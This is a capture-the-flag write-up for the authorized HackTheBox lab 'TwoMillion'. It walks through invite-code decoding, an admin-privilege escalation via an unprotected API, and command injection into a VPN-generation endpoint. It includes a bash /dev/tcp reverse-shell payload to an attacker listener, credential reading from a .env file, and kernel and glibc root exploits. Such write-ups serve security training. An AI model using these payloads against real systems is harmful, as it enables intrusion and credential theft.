# Technical writeup: HTB TwoMillion

Scope: authorized HTB lab. Target: Linux, nginx fronting a PHP application on `2million.htb`.

## 1. Reconnaissance

```bash
nmap -Pn -T4 -F -sV -sC --open <ip>
# 22/tcp ssh, 80/tcp nginx -> 301 to http://2million.htb/
```

The site is a nostalgic HTB portal with `/invite` and `/login`. `/invite` loads `/js/inviteapi.min.js`.

## 2. Invite code

The JS bundle is packed with `eval(function(p,a,c,k,e,d){...})`. Decoding it manually reveals two functions:

- `verifyInviteCode(code)` → `POST /api/v1/invite/verify`
- `makeInviteCode()` → `POST /api/v1/invite/how/to/generate`

`how/to/generate` returns ROT13:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate
# {"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr,...","enctype":"ROT13"}}
```

ROT13 decode → `POST /api/v1/invite/generate`; the returned `code` is Base64-encoded. Register with `POST /api/v1/user/register` using `code`, `username`, `email`, `password`, `password_confirmation`; log in with the **email** address, not the username.

Mistake encountered: calling `/invite/verify` on a generated code consumed it; generate a fresh code and register immediately.

## 3. Broken access control

Endpoint mapping by method probing showed:

```
/api/v1/admin/settings/update   PUT
/api/v1/admin/vpn/generate      POST
/api/v1/admin/auth              GET
```

An ordinary user could PUT to the admin settings endpoint:

```bash
curl -b cookies.txt -X PUT -H 'Content-Type: application/json' \
  -d '{"email":"<redacted>","is_admin":1}' \
  http://2million.htb/api/v1/admin/settings/update
# {"id":13,"username":"<redacted>","is_admin":1}
```

## 4. Command injection → remote shell

`POST /api/v1/admin/vpn/generate` accepts `username`; a marker such as `testuser;echo INJECTED_MARKER` appeared in the response as `INJECTED_MARKER.ovpn`, confirming the value is interpolated into a shell command with a `.ovpn` suffix.

```bash
nc -lvnp 4444
# revshell.json: {"username":"x;bash -c 'bash -i >& /dev/tcp/<tun0>/4444 0>&1' ;#"}
curl -b cookies.txt -X POST -H 'Content-Type: application/json' \
  --data-binary @revshell.json http://2million.htb/api/v1/admin/vpn/generate
```

The `#` comments out the appended suffix. A pty-backed listener was needed for further interaction.

## 5. Lateral movement

```bash
cat /var/www/html/.env
# DB_USERNAME=admin / DB_PASSWORD=<redacted>
ssh admin@<ip>
cat /home/admin/user.txt
```

## 6. Root: CVE-2023-0386 (OverlayFS)

Kernel 5.15.70, Ubuntu 22.04. Compile `puckiestyle/CVE-2023-0386` on the target, start FUSE (`./fuse ./ovlcap/lower ./gc`), then run `./exp`. The stock payload spawns an interactive root shell that a non-interactive channel cannot drive; we replaced it with a translet-style helper that writes `/root/root.txt` to `/tmp/rootflag`, then read that file.

## 7. Root: CVE-2023-4911 (Looney Tunables)

glibc 2.35; trigger variable `GLIBC_TUNABLES`. We built and ran a Looney Tunables PoC and used an interactive shell to confirm `uid=0(root)`. This provided an independent second root path.

## 8. Flag handling

Visual transcription of the root flag produced two rejected submissions. The exact bytes were recovered by having the target post `flag_out.txt` to a local HTTP collector (`curl --data-binary` from a downloaded batch script) and submitting the received string.

## Evidence

- User: `<redacted>`
- Root: `<redacted>`
- HTB: "You have solved TwoMillion!"
